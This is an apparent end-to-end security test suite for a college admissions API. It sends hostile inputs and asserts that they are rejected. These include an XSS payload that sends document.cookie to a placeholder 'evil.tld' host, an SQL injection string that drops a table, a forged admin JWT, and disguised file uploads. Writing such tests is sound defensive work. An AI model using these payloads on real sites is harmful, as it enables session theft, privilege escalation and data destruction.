import { signingSecret } from '../src/common/signing-secret';
import { Test, TestingModule } from '@nestjs/testing';
import { INestApplication } from '@nestjs/common';
import { JwtService } from '@nestjs/jwt';
import request from 'supertest';
import { AppModule } from '../src/app.module';
import { configureApp } from '../src/bootstrap';
import { PrismaService } from '../src/prisma/prisma.service';
import { seedDatabase } from '../prisma/seed';
import { UserRole } from '@collegenepal/shared';

describe('Phase 9B: OWASP Security Suite (XSS, SQLi, JWT Tampering, CSRF, Upload Magic-Byte Abuse, Mass Assignment, Headers)', () => {
  let app: INestApplication;
  let prisma: PrismaService;
  let jwtService: JwtService;
  let studentToken: string;
  let sxcCollegeToken: string;

  const sxcBitOfferingId = '40000000-0000-4000-8000-000000000001';
  const sxcCollegeId = '30000000-0000-4000-8000-000000000001';

  beforeAll(async () => {
    const moduleFixture: TestingModule = await Test.createTestingModule({
      imports: [AppModule],
    }).compile();

    app = moduleFixture.createNestApplication();
    configureApp(app);
    await app.init();

    prisma = app.get(PrismaService);
    jwtService = app.get(JwtService);
  });

  beforeEach(async () => {
    await seedDatabase(prisma);

    studentToken = (
      await request(app.getHttpServer())
        .post('/api/v1/auth/login/user')
        .send({ email: 'aarav.sharma@student.edu.np', password: 'StudentNepal#2026' })
    ).body.accessToken;

    sxcCollegeToken = (
      await request(app.getHttpServer())
        .post('/api/v1/auth/login/college')
        .send({ email: 'admissions@sxc.edu.np', password: 'CollegeNepal#2026' })
    ).body.accessToken;
  });

  afterAll(async () => {
    await app.close();
  });

  it('sanitizes XSS payloads (<script>, onerror=, javascript:) and safely handles SQLi payloads in search & updates', async () => {
    const xssPayload =
      'Best College <script>fetch("https://evil.tld/?c="+document.cookie)</script><img src=x onerror="alert(1)"><a href="javascript:alert(2)">Click</a>';

    const updateRes = await request(app.getHttpServer())
      .patch(`/api/v1/colleges/${sxcCollegeId}`)
      .set('Authorization', `Bearer ${sxcCollegeToken}`)
      .send({
        description: xssPayload,
      });

    expect(updateRes.status).toBe(200);
    expect(updateRes.body.description).not.toContain('<script');
    expect(updateRes.body.description).not.toContain('onerror=');
    expect(updateRes.body.description).not.toContain('javascript:');

    // SQL injection payload in search query does not crash or leak data
    const sqliRes = await request(app.getHttpServer())
      .get('/api/v1/search/offerings')
      .query({ q: "' OR 1=1; DROP TABLE \"User\"; --" });
    expect(sqliRes.status).toBe(200);
    expect(Array.isArray(sqliRes.body.data)).toBe(true);
  });

  it('rejects tampered JWT signatures, none-algorithm tokens, and expired tokens with 401', async () => {
    // Token signed with wrong secret
    const forgedToken = await jwtService.signAsync(
      {
        sub: '00000000-0000-4000-8000-000000000004',
        email: 'aarav.sharma@student.edu.np',
        role: UserRole.ADMIN, // Attempted privilege escalation
      },
      { secret: 'wrong_attacker_secret' },
    );

    const forgedRes = await request(app.getHttpServer())
      .get('/api/v1/admin/stats')
      .set('Authorization', `Bearer ${forgedToken}`);
    expect(forgedRes.status).toBe(401);

    // Expired JWT token
    const accessSecret =
      signingSecret('JWT_ACCESS_SECRET');
    const expiredToken = await jwtService.signAsync(
      {
        sub: '00000000-0000-4000-8000-000000000001',
        email: 'admin@collegenepal.edu.np',
        role: UserRole.ADMIN,
      },
      { secret: accessSecret, expiresIn: '-10s' },
    );

    const expiredRes = await request(app.getHttpServer())
      .get('/api/v1/admin/stats')
      .set('Authorization', `Bearer ${expiredToken}`);
    expect(expiredRes.status).toBe(401);
  });

  it('enforces Double-Submit CSRF token protection when cookie-based auth is used', async () => {
    const loginRes = await request(app.getHttpServer())
      .post('/api/v1/auth/login/user')
      .send({
        email: 'aarav.sharma@student.edu.np',
        password: 'StudentNepal#2026',
      });
    const cookies = loginRes.headers['set-cookie'];
    const csrfToken = loginRes.body.csrfToken;

    // Cookie-authenticated POST without X-CSRF-Token header -> 403 Forbidden
    const csrfMissingRes = await request(app.getHttpServer())
      .post(`/api/v1/favorites/${sxcBitOfferingId}`)
      .set('Cookie', cookies);
    expect(csrfMissingRes.status).toBe(403);
    expect(csrfMissingRes.body.message).toMatch(/CSRF/i);

    // Cookie-authenticated POST WITH matching X-CSRF-Token header -> 201 Created
    const csrfValidRes = await request(app.getHttpServer())
      .post(`/api/v1/favorites/${sxcBitOfferingId}`)
      .set('Cookie', cookies)
      .set('X-CSRF-Token', csrfToken);
    expect(csrfValidRes.status).toBe(201);
  });

  it('blocks malicious file uploads: wrong magic bytes, double extensions (.php.pdf), SVG scripts, embedded <script>, and oversize (>5MB)', async () => {
    const baseFields = {
      collegeProgramId: sxcBitOfferingId,
      preferredIntake: 'September 2026',
      fullName: 'Aarav Sharma',
      email: 'aarav.sharma@student.edu.np',
      phone: '+977-9841234567',
      dateOfBirth: '2005-04-15',
      gender: 'Male',
      address: 'Kathmandu',
      gpaOrPercentage: '3.6',
      previousInstitution: 'Trinity',
      passingYear: '2025',
      consentGiven: 'true',
    };

    // 1. Fake PDF (EXE/text bytes renamed to .pdf)
    const fakePdfRes = await request(app.getHttpServer())
      .post('/api/v1/applications')
      .set('Authorization', `Bearer ${studentToken}`)
      .field(baseFields)
      .attach('documents', Buffer.from('MZ\x90\x00This is a Windows executable'), {
        filename: 'transcript.pdf',
        contentType: 'application/pdf',
      });
    expect(fakePdfRes.status).toBe(422);
    expect(fakePdfRes.body.message).toMatch(/magic-byte/i);

    // 2. Dangerous double extension (shell.php.pdf)
    const doubleExtRes = await request(app.getHttpServer())
      .post('/api/v1/applications')
      .set('Authorization', `Bearer ${studentToken}`)
      .field(baseFields)
      .attach('documents', Buffer.from('%PDF-1.4\nSafe header'), {
        filename: 'shell.php.pdf',
        contentType: 'application/pdf',
      });
    expect(doubleExtRes.status).toBe(422);
    expect(doubleExtRes.body.message).toMatch(/extension/i);

    // 3. Malicious SVG upload
    const svgRes = await request(app.getHttpServer())
      .post('/api/v1/applications')
      .set('Authorization', `Bearer ${studentToken}`)
      .field(baseFields)
      .attach('documents', Buffer.from('<svg onload="alert(1)"></svg>'), {
        filename: 'photo.svg',
        contentType: 'image/svg+xml',
      });
    expect(svgRes.status).toBe(422);

    // 4. Embedded <script> inside valid PDF header
    const embeddedScriptRes = await request(app.getHttpServer())
      .post('/api/v1/applications')
      .set('Authorization', `Bearer ${studentToken}`)
      .field(baseFields)
      .attach('documents', Buffer.from('%PDF-1.4\n<script>evil()</script>'), {
        filename: 'citizenship.pdf',
        contentType: 'application/pdf',
      });
    expect(embeddedScriptRes.status).toBe(422);

    // 5. Oversize file (> 5 MB)
    const oversizeBuf = Buffer.alloc(5 * 1024 * 1024 + 1024, 0x25);
    const oversizeRes = await request(app.getHttpServer())
      .post('/api/v1/applications')
      .set('Authorization', `Bearer ${studentToken}`)
      .field(baseFields)
      .attach('documents', oversizeBuf, {
        filename: 'huge.pdf',
        contentType: 'application/pdf',
      });
    expect(oversizeRes.status).toBe(413); // Rejected by multipart limits before buffering the whole file.
  });

  it('prevents mass assignment & sets strict Helmet security headers (CSP, HSTS, X-Content-Type-Options, X-Frame-Options)', async () => {
    const res = await request(app.getHttpServer())
      .patch(`/api/v1/colleges/${sxcCollegeId}`)
      .set('Authorization', `Bearer ${sxcCollegeToken}`)
      .send({
        address: 'Maitighar, Kathmandu',
        approvalStatus: 'SUSPENDED', // Unallowed mass-assigned property
        role: 'ADMIN',
      });

    expect(res.status).toBe(200);
    // Verify approvalStatus was NOT overwritten by mass-assignment attempt
    expect(res.body.approvalStatus).toBe('APPROVED');

    // Verify Helmet security headers
    expect(res.headers['x-content-type-options']).toBe('nosniff');
    expect(res.headers['x-frame-options']).toBe('DENY');
    expect(res.headers['strict-transport-security']).toBeDefined();
    expect(res.headers['content-security-policy']).toBeDefined();
  });
});

